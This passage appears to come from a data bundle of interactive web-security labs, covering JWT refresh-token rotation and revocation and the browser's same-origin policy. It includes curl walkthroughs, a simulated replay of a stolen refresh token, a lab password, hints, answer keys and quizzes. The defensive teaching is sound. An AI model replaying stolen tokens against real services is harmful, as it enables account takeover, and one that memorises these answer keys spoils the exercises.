somebody sends the **access** token to `/token/refresh`? Read the field `error`",type:"answer_submitted",prompt:"Value",accept:["invalid_grant"],see:{t:"Two tokens",id:"s-two-tokens"},near:[{k:"ans",v:"invalid_token",html:"This is the answer of the services. What does <code>/token/refresh</code> say?"},{k:"ans",v:"unknown refresh token",html:"This is the message. What stands at <code>error</code>?"}],hints:["The same request as before, but with <code>$T</code> instead of <code>$R</code>.","<code>curl -d &quot;refresh_token=$T&quot; https://fleet.harbourline.lab/token/refresh</code>","The field <code>error</code> says <strong>invalid_grant</strong>. This word comes from the standard OAuth 2.0."],learnHtml:"Each token has its own door. The access token opens the services, the refresh token opens only the refresh. A server that mixes them up gives a thief a longer life than he deserves.",answer:{v:"invalid_grant"},titleHtml:"What happens if somebody sends the <strong>access</strong> token to <code>/token/refresh</code>? Read the field <code>error</code>"},{id:"out",title:"Now the complaint of Martin. Sign in, and sign out with the refresh token at `/logout`. Then ask for `/ships` with the access token. You are still inside",type:"simulated_state",condition:"fleetghost(200)",see:{t:"Signing out",id:"s-signing-out"},near:[{k:"if",cond:"sentLike(/POST https:\\/\\/fleet\\S+\\/logout 200/)",html:"You are signed out. Now use the access token <code>$T</code> that came from the <strong>same</strong> sign-in."},{k:"prog",name:"curl"}],hints:["Sign in, and store <code>$T</code> and <code>$R</code>.","<code>curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/logout</code>","Then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code>. The ships still come."],learnHtml:"Martin is right. The sign-out ends the refresh token, and that is all. The access token was signed earlier, and its end is still in the future. The service checks it, and finds nothing wrong.",answer:{cmds:["A=$(curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login)",`T=$(echo "$A" | grep access_token | cut -d'"' -f4)`,`R=$(echo "$A" | grep refresh_token | cut -d'"' -f4)`,'curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/logout','curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/ships']},titleHtml:"Now the complaint of Martin. Sign in, and sign out with the refresh token at <code>/logout</code>. Then ask for <code>/ships</code> with the access token. You are still inside"},{id:"minutes",title:"The server cannot reach the access token any more. For how many minutes at most does it go on after a sign-out?",type:"answer_submitted",prompt:"Minutes",accept:["15","15 minutes","fifteen"],see:{t:"Signing out",id:"s-signing-out"},near:[{k:"ans",v:"900",html:"These are the seconds. Divide by 60."},{k:"ans",v:"14",html:"Those are the days of the refresh token. It is ended at once. The question is about the access token."}],hints:["<code>grep ACCESS_TOKEN_SECONDS /srv/fleet/settings.py</code>","900 seconds. Divide by 60.","At most <strong>15</strong> minutes."],learnHtml:"How bad is it? That depends on one number. In the worst case, somebody signs out directly after the sign-in.",answer:{v:"15"},titleHtml:"The server cannot reach the access token any more. For how many minutes at most does it go on after a sign-out?"},{id:"shorter",title:"Make the gap smaller: access tokens live only **5 minutes** from now on. Sign in, and look at `expires_in`",type:"simulated_state",condition:'setting(fleet, ACCESS_TOKEN_SECONDS == 300) && rawLike(/"expires_in": 300/)',see:{t:"Signing out",id:"s-signing-out"},near:[{k:"if",cond:"setting(fleet, ACCESS_TOKEN_SECONDS == 5)",html:"These are seconds. Five minutes are 300."},{k:"if",cond:"setting(fleet, ACCESS_TOKEN_SECONDS == 300)",html:"The setting is active. Sign in once, and look at <code>expires_in</code>."}],hints:["<code>ACCESS_TOKEN_SECONDS = 300</code>, then restart.","Sign in again. The answer says <code>&quot;expires_in&quot;: 300</code>.","Tokens that were made before keep their old end."],learnHtml:"The simplest way: make the number smaller. It costs nothing but a few more refreshes, and nobody sees them. Many services use five to fifteen minutes.",answer:{cmds:["sudo sed -i 's/^ACCESS_TOKEN_SECONDS.*/ACCESS_TOKEN_SECONDS = 300/' /srv/fleet/settings.py","sudo systemctl restart fleet","curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login"]},titleHtml:"Make the gap smaller: access tokens live only <strong>5 minutes</strong> from now on. Sign in, and look at <code>expires_in</code>"},{id:"list",title:"For our ships, even five minutes are too long. Set `CHECK_REVOKED` to `True`: the service looks up each token in the list of ended sign-ins. Sign in, sign out, and prove that the access token is dead at once",type:"simulated_state",condition:"setting(fleet, CHECK_REVOKED == True) && fleetghost(401)",see:{t:"Signing out",id:"s-signing-out"},near:[{k:"if",cond:"setting(fleet, CHECK_REVOKED == True)",html:"The setting is active. Test it: sign in, sign out with <code>$R</code>, then ask for the ships with <code>$T</code>."},{k:"prog",name:"systemctl"}],hints:["<code>CHECK_REVOKED = True</code>, then restart.","The same test as before: sign in, sign out, then <code>/ships</code> with the access token of this sign-in.","The answer is 401: token was revoked."],learnHtml:"If five minutes are too long, the service must look into a list with every request. It finds the number of the sign-in in the claim <code>jti</code>. Now a sign-out works at once, and the service has to do more work.",answer:{cmds:["sudo sed -i 's/^CHECK_REVOKED.*/CHECK_REVOKED = True/' /srv/fleet/settings.py","sudo systemctl restart fleet","A=$(curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login)",`T=$(echo "$A" | grep access_token | cut -d'"' -f4)`,`R=$(echo "$A" | grep refresh_token | cut -d'"' -f4)`,'curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/logout','curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/ships']},titleHtml:"For our ships, even five minutes are too long. Set <code>CHECK_REVOKED</code> to <code>True</code>: the service looks up each token in the list of ended sign-ins. Sign in, sign out, and prove that the access token is dead at once"}],flags:[],quiz:[{id:"q1",prompt:"Why does the access token live only a few minutes?",options:["Because the server deletes it after each request","A stolen one is soon worthless","So that people learn their password by heart","Because it becomes too long with time"],correct:1,explanation:"The service believes the token until its end, without asking anybody. So the end must be near.",promptHtml:"Why does the access token live only a few minutes?",optionsHtml:["Because the server deletes it after each request","A stolen one is soon worthless","So that people learn their password by heart","Because it becomes too long with time"],explHtml:"The service believes the token until its end, without asking anybody. So the end must be near."},{id:"q2",prompt:"Which token goes to the services with **every** request?",options:["The access token","Neither of them","The refresh token","Both of them"],correct:0,explanation:"The refresh token goes only to one address, that of the sign-in server, and only now and then. So it can be lost in fewer places.",promptHtml:"Which token goes to the services with <strong>every</strong> request?",optionsHtml:["The access token","Neither of them","The refresh token","Both of them"],explHtml:"The refresh token goes only to one address, that of the sign-in server, and only now and then. So it can be lost in fewer places."},{id:"q3",prompt:"An old refresh token is used again. The server ends the whole sign-in. Why also for the honest user?",options:["The honest user has made a mistake with the password","The clock of the server is wrong","Refresh tokens end after two uses","The server cannot tell who the thief is"],correct:3,explanation:"Two people have the same token, and one of them is a thief. The honest user signs in again with the password. The thief cannot.",promptHtml:"An old refresh token is used again. The server ends the whole sign-in. Why also for the honest user?",optionsHtml:["The honest user has made a mistake with the password","The clock of the server is wrong","Refresh tokens end after two uses","The server cannot tell who the thief is"],explHtml:"Two people have the same token, and one of them is a thief. The honest user signs in again with the password. The thief cannot."},{id:"q4",prompt:"A browser app needs a refresh token. Which place is the best one?",options:["A cookie with HttpOnly and a narrow Path","A variable that is written into the page","The address of the page","localStorage, because it survives a restart of the browser"],correct:0,explanation:"No script can read it, and with `Path=/token` the browser sends it only to the address that needs it.",promptHtml:"A browser app needs a refresh token. Which place is the best one?",optionsHtml:["A cookie with HttpOnly and a narrow Path","A variable that is written into the page","The address of the page","localStorage, because it survives a restart of the browser"],explHtml:"No script can read it, and with <code>Path=/token</code> the browser sends it only to the address that needs it."},{id:"q5",prompt:"`CHECK_REVOKED` is on. What is lost?",options:["The check without a look into a list","The possibility to sign out by hand at any time","The signature of the token","The end date of the token"],correct:0,explanation:"Each request needs a look into the list. With this, the JWT behaves nearly like a session. It is a choice: speed, or an end at once.",promptHtml:"<code>CHECK_REVOKED</code> is on. What is lost?",optionsHtml:["The check without a look into a list","The possibility to sign out by hand at any time","The signature of the token","The end date of the token"],explHtml:"Each request needs a look into the list. With this, the JWT behaves nearly like a session. It is a choice: speed, or an end at once."}],groups:[{title:"A pair of tokens",checks:["two","begin","days","renew"]},{title:"The long one is stolen",checks:["again","rotate","reuse","wrong"]},{title:"Signing out",checks:["out","minutes","shorter","list"]}],walk:`<ol>
<li>Run the command from the task. Read the names in the answer.</li>
<li>The first three lines from &quot;In the terminal&quot;, then <code>jwt decode $R</code>, and <code>echo $R</code>.</li>
<li><code>grep REFRESH_TOKEN_SECONDS /srv/fleet/settings.py</code></li>
<li><code>labclock +20m</code>, then <code>A=$(curl -s -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh)</code>, <code>T=...</code> again, and <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code></li>
<li><code>curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh</code></li>
<li><code>REFRESH_ROTATE = True</code>, <code>sudo systemctl restart fleet</code>. Sign in, and step 5 two times.</li>
<li><code>REFRESH_REUSE_ENDS_ALL = True</code>, restart. Sign in. The thief: <code>B=$(curl -s -d &quot;refresh_token=$R&quot; .../token/refresh)</code>. Mary: the same with <code>$R</code>. The thief again, with the new token from <code>$B</code>.</li>
<li><code>curl -d &quot;refresh_token=$T&quot; https://fleet.harbourline.lab/token/refresh</code></li>
<li>Sign in. <code>curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/logout</code>, then <code>/ships</code> with <code>$T</code>.</li>
<li>Look at <code>ACCESS_TOKEN_SECONDS</code>, and divide by 60.</li>
<li><code>ACCESS_TOKEN_SECONDS = 300</code>, restart, sign in.</li>
<li><code>CHECK_REVOKED = True</code>, restart, and step 9 again.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Why many services give you two tokens</li>
<li>How to get a new access token</li>
<li>How rotation makes a theft visible</li>
<li>Why a sign-out is difficult with JWT, and what you can do</li>
</ul>
<h2 id="s-the-problem">The problem</h2>
<p>A JWT carries everything in itself. The service checks the signature and the end, and asks nobody. That is fast. But it has a price: <strong>nobody can take the token back</strong>. If it is stolen, it works until its end. If you sign out, it works until its end.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>The token lives</th>
<th>Good</th>
<th>Bad</th>
</tr>
</thead>
<tbody><tr>
<td>5 minutes</td>
<td>A stolen one is soon worthless</td>
<td>You sign in all day long</td>
</tr>
<tr>
<td>30 days</td>
<td>Comfortable</td>
<td>A thief has a month</td>
</tr>
</tbody></table></div>
<h2 id="s-two-tokens">Two tokens</h2>
<p>The answer is a pair:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th><strong>Access token</strong></th>
<th><strong>Refresh token</strong></th>
</tr>
</thead>
<tbody><tr>
<td>What for</td>
<td>Shown to the service with every request</td>
<td>Only to get a new access token</td>
</tr>
<tr>
<td>Lives</td>
<td>Minutes</td>
<td>Days or weeks</td>
</tr>
<tr>
<td>Form</td>
<td>Often a JWT</td>
<td>Mostly <strong>opaque</strong>: a random text without meaning</td>
</tr>
<tr>
<td>Goes to</td>
<td>All services</td>
<td>Only one address of the sign-in server</td>
</tr>
<tr>
<td>Can be ended</td>
<td>Hardly</td>
<td>Yes. The server has a list of them</td>
</tr>
</tbody></table></div>
<pre><code>POST /login            -&gt;  access_token (15 min), refresh_token (14 days)
GET  /ships            -&gt;  with the access token
...                        after 15 minutes: 401, token has expired
POST /token/refresh    -&gt;  with the refresh token: a new access_token
GET  /ships            -&gt;  with the new access token
</code></pre>
<p>The app does this in the background. You notice nothing. The server can say no at the refresh: if the user has left the company, or has signed out.</p>
<p>In the terminal:</p>
<pre><code>A=$(curl -s -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://fleet.harbourline.lab/login)
T=$(echo &quot;$A&quot; | grep access_token | cut -d&#39;&quot;&#39; -f4)
R=$(echo &quot;$A&quot; | grep refresh_token | cut -d&#39;&quot;&#39; -f4)

curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh
</code></pre>
<p>These names come from OAuth 2.0, the standard for &quot;sign in with ...&quot;. How OAuth itself works, you will see in the module &quot;Authentication and access control&quot;.</p>
<h2 id="s-rotation">Rotation</h2>
<p>The refresh token is the more valuable one. If somebody copies it, he can make access tokens for two weeks. So a good server uses <strong>rotation</strong>: a refresh token works exactly once. The answer brings a new one, and the old one is dead.</p>
<p>Now a theft becomes visible:</p>
<ol>
<li>The thief has copied the token R1.</li>
<li>The thief uses R1. He gets R2. R1 is dead now.</li>
<li>The app of Mary knows nothing of this, and uses R1.</li>
<li>The server sees: R1 has been used before. <strong>Two people have the same token.</strong></li>
<li>It cannot know which one is the thief. So it ends the whole family: R1, R2, and everything that came from this sign-in.</li>
</ol>
<p>Mary has to sign in again. The thief cannot. It works the other way round, too, if Mary is faster than the thief. The best practice for OAuth, <strong>RFC 9700</strong> of 2025, asks for rotation or for tokens that are tied to one device.</p>
<p>The server stores only a hash of each refresh token. It treats them like passwords.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Good value</th>
</tr>
</thead>
<tbody><tr>
<td><code>REFRESH_ROTATE</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td><code>REFRESH_REUSE_ENDS_ALL</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td><code>ACCESS_TOKEN_SECONDS</code></td>
<td><code>300</code> to <code>900</code></td>
</tr>
<tr>
<td><code>CHECK_REVOKED</code></td>
<td><code>True</code>, if a sign-out must work at once</td>
</tr>
</tbody></table></div>
<h2 id="s-signing-out">Signing out</h2>
<p>At the sign-out, the app throws both tokens away, and the server ends the refresh token. RFC 7009 calls this <strong>revocation</strong>. But a copy of the access token still works, until it is too old.</p>
<p>Three ways to deal with this:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>Effect</th>
<th>Price</th>
</tr>
</thead>
<tbody><tr>
<td>Short access tokens</td>
<td>The gap is a few minutes</td>
<td>More refreshes</td>
</tr>
<tr>
<td>A list of ended sign-ins (<strong>denylist</strong>)</td>
<td>Ended at once</td>
<td>Each request needs a look into the list</td>
</tr>
<tr>
<td>Change the secret</td>
<td>Everybody is out at once</td>
<td>Really everybody. Only for an emergency</td>
</tr>
</tbody></table></div>
<p>The number in the claim <code>jti</code> helps here: the list needs only the number, not the whole token. And an entry can be deleted when the token would have expired anyway.</p>
<p>So is JWT bad? No. It is good where many services must check without asking a central place, and where a few minutes do not matter. For one website with one server, a normal session is simpler, and it can be ended at any time.</p>
<h2 id="s-where-does-the-browser-keep-them">Where does the browser keep them?</h2>
<ul>
<li><strong>Refresh token:</strong> in a cookie with <code>HttpOnly</code>, <code>Secure</code>, <code>SameSite=Strict</code> and <code>Path=/token</code>. No script sees it, and it travels only to this one address.</li>
<li><strong>Access token:</strong> in a variable of the script. It is gone after a reload, and then the app gets a new one with the cookie.</li>
<li>Even safer: the browser gets no token at all, only a session cookie. A small server behind it keeps the tokens. This is called <strong>backend for frontend</strong>.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc9700.html" target="_blank" rel="noopener noreferrer">RFC 9700, Best Current Practice for OAuth 2.0 Security</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc7009.html" target="_blank" rel="noopener noreferrer">RFC 7009, Token Revocation</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">JSON Web Token Cheat Sheet, OWASP</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"12-same-origin",title:"The same-origin policy",summary:"You have your mailbox open in one tab and a silly page in another. Why can the silly page not read your mails? One rule of the browser stands between them. Walk along the wall, and find out what it holds back and what it lets through.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["same-origin policy","origin","site","fetch","iframe","devtools","console"],objectives:["Say what an origin is and compare two addresses","Say what a page may send and embed and what it may not read","Tell origin and site apart","Explain why curl does not care about the rule"],standards:{rfc:["RFC 6454"],cwe:["CWE-346"],owasp:["A01:2025"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["web","cookies"],apps:["tide","terminal","lens","files","guide"],open:["tide"],banner:!1,notify:{title:"From Lily: is one tab safe from the other?",body:"I always have the tide board open, and many other pages next to it. Can they look at each other? Tyler says that there is a wall between them. Please test this wall. The board is https://board.harbourline.lab, and I found a page that I do not trust: https://nosy.example.",icon:"tide"},files:[{path:"/home/learner/addresses.txt",age:2,content:`https://board.harbourline.lab/archive/2025
https://board.harbourline.lab:443/api/tide
http://board.harbourline.lab/
https://www.board.harbourline.lab/
https://board.harbourline.lab:8443/
https://harbourline.lab/
https://board.harbourline.example/
`}],web:{sites:["board","pics","rates","nosy"],start:"https://board.harbourline.lab/"}},checks:[{id:"origin",title:"Open `https://board.harbourline.lab/archive?year=2025#top`, and type `location.origin` into the console of the DevTools. What is the answer?",type:"answer_submitted",prompt:"Origin",accept:["https://board.harbourline.lab"],see:{t:"What is an origin?",id:"s-what-is-an-origin"},near:[{k:"ans",v:"board.harbourline.lab",html:"The scheme belongs to it. Copy the whole answer, without the quotes."},{k:"ans",v:"https://board.harbourline.lab/archive",html:"The path does not belong to it. What does the console say?"}],hints:["Open the address, then <code>DevTools</code>, <code>Console</code>.","Type <code>location.origin</code> and press Enter.",'The answer is <strong><a href="https://board.harbourline.lab" target="_blank" rel="noopener noreferrer">https://board.harbourline.lab</a></strong>. No path, no query, no fragment.'],learnHtml:"Every page has an origin. The browser calculates it from the address. The address in this task is long, but only a part of it counts. Ask the page itself.",answer:{v:"https://board.harbourline.lab"},titleHtml:"Open <code>https://board.harbourline.lab/archive?year=2025#top</code>, and type <code>location.origin</code> into the console of the DevTools. What is the answer?"},{id:"own",title:"Go to the start page of the board. Let a script read something from its **own** origin: `fetch('/api/tide').then((r) => r.json()).then(console.log)`",type:"simulated_state",condition:"console.log ~ /high/",see:{t:"The wall between the tabs",id:"s-the-wall-between-the-tabs"},near:[{k:"if",cond:"console.ran ~ /fetch\\('\\/api\\/tide'\\)\\s*$/",html:"The answer is only a promise. The rest of the line prints it: <code>.then((r) =&gt; r.json()).then(console.log)</code>."},{k:"if",cond:"tide.url ~ /nosy|rates/",html:"You are on another page. Open <code>https://board.harbourline.lab/</code> first."}],hints:["Open <code>https://board.harbourline.lab/</code>. The console runs inside this page.","Copy the whole line from the task into the console.","You see the times: high 14:52, low 08:41."],learnHtml:"A script may read what comes from its own house. The function <code>fetch</code> sends a request, and gives the answer to the script. This is how a page loads its data without a reload.",answer:{steps:["You see the times: high 14:52, low 08:41."]},titleHtml:"Go to the start page of the board. Let a script read something from its <strong>own</strong> origin: <code>fetch(&#39;/api/tide&#39;).then((r) =&gt; r.json()).then(console.log)</code>"},{id:"other",title:"Now from **another** origin: `fetch('https://rates.harbourline.lab/today').then((r) => r.json()).then(console.log)`",type:"simulated_state",condition:"corsLike(/^https:\\/\\/board\\.harbourline\\.lab GET https:\\/\\/rates\\.harbourline\\.lab\\/today /)",see:{t:"The wall between the tabs",id:"s-the-wall-between-the-tabs"},near:[{k:"if",cond:"tide.url ~ /^https:\\/\\/rates/",html:"On the page of the prices itself, the script may read them. Go back to <code>https://board.harbourline.lab/</code>."}],hints:["You must still be on <code>https://board.harbourline.lab/</code>.","<code>fetch(&#39;https://rates.harbourline.lab/today&#39;).then((r) =&gt; r.json()).then(console.log)</code>","The console says that the answer was blocked by the same-origin policy."],learnHtml:"The prices belong to the same company, and the name ends the same way. But the host is another one, and this is enough. Read the red line in the console.",answer:{steps:["The console says that the answer was blocked by the same-origin policy."]},titleHtml:"Now from <strong>another</strong> origin: <code>fetch(&#39;https://rates.harbourline.lab/today&#39;).then((r) =&gt; r.json()).then(console.log)</code>"},{id:"sent",title:"The console says: blocked. But look at the panel `Network`. Which status did the server answer?",type:"answer_submitted",prompt:"Number",accept:["200","200 ok"],see:{t:"Embed, send, read",id:"s-embed-send-read"},near:[{k:"ans",v:"403",html:"The server did not refuse anything. Look at the column <code>Status</code>."},{k:"ans",v:"0",html:"The script sees nothing. But what does the panel <code>Network</code> say?"}],hints:["<code>DevTools</code>, <code>Network</code>. Click the request <code>today</code>.","Look at the line <code>Status</code>, and at the note above it: The browser hid this answer from the script.","The status is <strong>200</strong>."],learnHtml:"Many people believe that the browser stops the request. Look closer. The server has received it, has worked on it, and has answered. The data is in your computer.",answer:{v:"200"},titleHtml:"The console says: blocked. But look at the panel <code>Network</code>. Which status did the server answer?"},{id:"curl",title:"Ask for the same address with curl. Does the rule stop curl, too?",type:"simulated_state",condition:"handLike(/^GET \\/today [\\s\\S]*\\nhost: ?rates\\.harbourline\\.lab[\\s\\S]*=>\\nHTTP\\/\\S+ 200/i)",see:{t:"Only in the browser",id:"s-only-in-the-browser"},near:[{k:"prog",name:"curl"}],hints:["In the terminal, the same address.","<code>curl https://rates.harbourline.lab/today</code>"],learnHtml:"Is the data secret now? No. The rule belongs to the browser. A program without a browser does not know it. The prices of today are public, so this is fine.",answer:{cmds:["curl https://rates.harbourline.lab/today"]},titleHtml:"Ask for the same address with curl. Does the rule stop curl, too?"},{id:"port",title:"The board also listens on another port. Try from the start page: `fetch('https://board.harbourline.lab:8443/api/tide')`. The same computer, the same name, and still another origin",type:"simulated_state",condition:"corsLike(/^https:\\/\\/board\\.harbourline\\.lab GET https:\\/\\/board\\.harbourline\\.lab:8443\\//)",see:{t:"What is an origin?",id:"s-what-is-an-origin"},near:[{k:"if",cond:"tide.url ~ /:8443/",html:"You are on the page of port 8443 yourself. Open <code>https://board.harbourline.lab/</code> without a port."}],hints:["In the console of <code>https://board.harbourline.lab/</code>.","<code>fetch(&#39;https://board.harbourline.lab:8443/api/tide&#39;)</code>","The console says blocked, and names the reason."],learnHtml:"The same computer, the same name, the same program. Only the number of the door is different. For the browser, this is a stranger, because another person could run a program behind another door.",answer:{steps:["The console says blocked, and names the reason."]},titleHtml:"The board also listens on another port. Try from the start page: <code>fetch(&#39;https://board.harbourline.lab:8443/api/tide&#39;)</code>. The same computer, the same name, and still another origin"},{id:"count",title:"How many addresses in `~/addresses.txt` have the same **origin** as `https://board.harbourline.lab/`?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"What is an origin?",id:"s-what-is-an-origin"},near:[{k:"ans",v:"1",html:"Port 443 is the normal one for https. It does not make a difference."},{k:"ans",v:"3",html:"One of them differs in the scheme or the port. Look at <code>http://</code> and at <code>:8443</code>."}],hints:["<code>cat ~/addresses.txt</code>","The path does not matter, and <code>:443</code> is the normal port of https.","The first and the second line. So there are <strong>2</strong>."],learnHtml:"Now you are the browser. Compare each address with <code>https://board.harbourline.lab/</code>: the scheme, the host, the port. If the port is missing, it is 443 for https.",answer:{v:"2"},titleHtml:"How many addresses in <code>~/addresses.txt</code> have the same <strong>origin</strong> as <code>https://board.harbourline.lab/</code>?"},{id:"site",title:"And how many of them belong to the same **site**?",detail:"The site is the scheme and the registered name. Host and port do not matter",type:"answer_submitted",prompt:"Number",accept:["5","five"],see:{t:"Origin and site",id:"s-origin-and-site"},near:[{k:"ans",v:"6",html:"Look at the scheme. <code>http</code> and <code>https</code> are not the same site."},{k:"ans",v:"4",html:"The port does not matter for a site. Count <code>:8443</code>, too."},{k:"ans",v:"7",html:"One address has another ending, and one has another scheme."}],hints:["The registered name is <code>harbourline.lab</code>. Everything in front of it does not matter, and the port does not matter either.","The scheme does matter. And one address in the list has another ending.","All but <code>http://...</code> and <code>harbourline.example</code>. So there are <strong>5</strong>."],learnHtml:"The site is a larger circle. It asks only: https or not, and who has registered the name? The cookies with SameSite use this circle.",answer:{v:"5"},titleHtml:"And how many of them belong to the same <strong>site</strong>?",detailHtml:"The site is the scheme and the registered name. Host and port do not matter"},{id:"picture",title:"The page of the board shows a picture from another origin, and nobody complains. From which host does it come?",type:"answer_submitted",prompt:"Host",accept:["pics.harbourline.lab","https://pics.harbourline.lab"],see:{t:"Embed, send, read",id:"s-embed-send-read"},near:[{k:"ans",v:"board.harbourline.lab",html:"This is the page around it. Look at the address of the picture."}],hints:["Open the start page. <code>Network</code>, click <code>ship.svg</code>, and read the address.","Or <code>curl -s https://board.harbourline.lab/ | grep img</code>","It comes from <strong>pics.harbourline.lab</strong>."],learnHtml:"On the start page of the board there is a ship. It does not come from the board. The browser fetches it and shows it to you. You may look, only the script may not.",answer:{v:"pics.harbourline.lab"},titleHtml:"The page of the board shows a picture from another origin, and nobody complains. From which host does it come?"},{id:"frame",title:"The prices stand in a frame of another origin. You can see them, but can the page read them? Try `document.querySelector('iframe').contentDocument` in the console",type:"simulated_state",condition:"console.ran ~ /contentDocument/ && console.result ~ /^null$/",see:{t:"Embed, send, read",id:"s-embed-send-read"},near:[{k:"if",cond:"console.result ~ /null/ && tide.url ~ /archive/",html:"This page has no frame. Use the start page <code>https://board.harbourline.lab/</code>."},{k:"if",cond:"console.result ~ /Cannot read|null \\(/",html:"There is no frame on this page. Open <code>https://board.harbourline.lab/</code>."}],hints:["Open the start page of the board. The frame with the price is at the bottom.","Type the line from the task into the console.","The answer is <code>null</code>: there is a document, but not for you."],learnHtml:"A frame is a page inside a page. If its origin is another one, the outer page sees only a closed window. The console says so with one word.",answer:{steps:["The answer is <code>null</code>: there is a document, but not for you."]},titleHtml:"The prices stand in a frame of another origin. You can see them, but can the page read them? Try <code>document.querySelector(&#39;iframe&#39;).contentDocument</code> in the console"},{id:"nosy",title:"Now the stranger: open `https://nosy.example/`, and press the button that reads the tide board. The wall stands",type:"simulated_state",condition:"corsLike(/^https:\\/\\/nosy\\.example GET https:\\/\\/board\\.harbourline\\.lab\\/api\\/tide/)",see:{t:"The wall between the tabs",id:"s-the-wall-between-the-tabs"},near:[{k:"if",cond:"tide.url ~ /nosy\\.example/",html:"You are there. Press the first button."}],hints:["Open <code>https://nosy.example/</code>.","Press <code>Read the tide board of Harbourline</code>.","The page says itself: the browser did not let me read it."],learnHtml:"Until now, both sides belonged to us. Now a page that only wants your data. It sends the request with your browser. See if it gets something for it.",answer:{steps:["The page says itself: the browser did not let me read it."]},titleHtml:"Now the stranger: open <code>https://nosy.example/</code>, and press the button that reads the tide board. The wall stands"},{id:"header",title:"Look at this request in `Network`. The browser told the board how near the sender is. Which value has the header `Sec-Fetch-Site`?",type:"answer_submitted",prompt:"Value",accept:["cross-site"],see:{t:"Origin and site",id:"s-origin-and-site"},near:[{k:"ans",v:"same-site",html:"That is for hosts of the same company. This page is <code>nosy.example</code>."},{k:"ans",v:"cors",html:"This is the value of <code>Sec-Fetch-Mode</code>. Look one line further."}],hints:["<code>Network</code>, click the request <code>tide</code>. It is the one with the type fetch.","<code>Headers</code>, <code>Request headers</code>, <code>Sec-Fetch-Site</code>.","The value is <strong>cross-site</strong>. From <code>rates</code> or <code>pics</code> it would be <code>same-site</code>."],learnHtml:"The server could have known that this request came from outside. The browser wrote it into a header, and no script can change it. You know it from the lab about CSRF.",answer:{v:"cross-site"},titleHtml:"Look at this request in <code>Network</code>. The browser told the board how near the sender is. Which value has the header <code>Sec-Fetch-Site</code>?"},{id:"cookie",title:"Cookies are older than this rule, and they do not know ports. Open `https://board.harbourline.lab:8443/`, and see that it gets the cookie `view` of the other origin",type:"simulated_state",condition:"gotcookie(https://board.harbourline.lab:8443/, view)",see:{t:"Origin and site",id:"s-origin-and-site"},near:[{k:"if",cond:"tide.url ~ /:8443/",html:"The page is open, but the cookie did not come along. Open <code>https://board.harbourline.lab/</code> once, so that you get it, and then this one again."}],hints:["The start page has given you a cookie, <code>view</code>. Now open <code>https://board.harbourline.lab:8443/</code>.","<code>Network</code>, click the first request, tab <code>Cookies</code>.","Under <code>Sent</code> stands <code>view</code>, although it came from port 443."],learnHtml:"One thing does not fit into the picture. For a script, port 8443 is a stranger. For a cookie, it is not. Cookies were invented before the rule, and nobody could change them later without breaking the web.",answer:{steps:["Under <code>Sent</code> stands <code>view</code>, although it came from port 443."]},titleHtml:"Cookies are older than this rule, and they do not know ports. Open <code>https://board.harbourline.lab:8443/</code>, and see that it gets the cookie <code>view</code> of the other origin"}],flags:[],quiz:[{id:"q1",prompt:"Which three things make an origin?",options:["Scheme, host and port","Protocol, IP address and certificate","Name, password and time","Host, path and query"],correct:0,explanation:"All three must be equal. The path does not matter. If the port is not written, it is 443 for https and 80 for http.",promptHtml:"Which three things make an origin?",optionsHtml:["Scheme, host and port","Protocol, IP address and certificate","Name, password and time","Host, path and query"],explHtml:"All three must be equal. The path does not matter. If the port is not written, it is 443 for https and 80 for http."},{id:"q2",prompt:"A script on `https://a.example` calls `fetch('https://b.example/list')`. Nothing else is set up. What happens?",options:["The script may not read the answer","The script gets an empty list","The browser does not send anything","The server refuses the request"],correct:0,explanation:"For simple requests, the wall stands on the way back. So the rule protects secrets, but it does not stop a request that changes something.",promptHtml:"A script on <code>https://a.example</code> calls <code>fetch(&#39;https://b.example/list&#39;)</code>. Nothing else is set up. What happens?",optionsHtml:["The script may not read the answer","The script gets an empty list","The browser does not send anything","The server refuses the request"],explHtml:"For simple requests, the wall stands on the way back. So the rule protects secrets, but it does not stop a request that changes something."},{id:"q3",prompt:"Which of these is allowed between two origins, without any permission?",options:["To look into its frame","To read its local storage","To show a picture of the other one","To read the text of the other one"],correct:2,explanation:"The web lives from links and pictures between sites. A page may embed and send. It may not read.",promptHtml:"Which of these is allowed between two origins, without any permission?",optionsHtml:["To look into its frame","To read its local storage","To show a picture of the other one","To read the text of the other one"],explHtml:"The web lives from links and pictures between sites. A page may embed and send. It may not read."},{id:"q4",prompt:"Why does curl get the data, although the browser blocks it?",options:["curl uses a secret port","curl sends a better header","The server knows curl and trusts it","The rule lives only in the browser"],correct:3,explanation:"The rule protects the person who is signed in inside the browser. curl does not have her cookies. If data must be secret, the server needs a real check.",promptHtml:"Why does curl 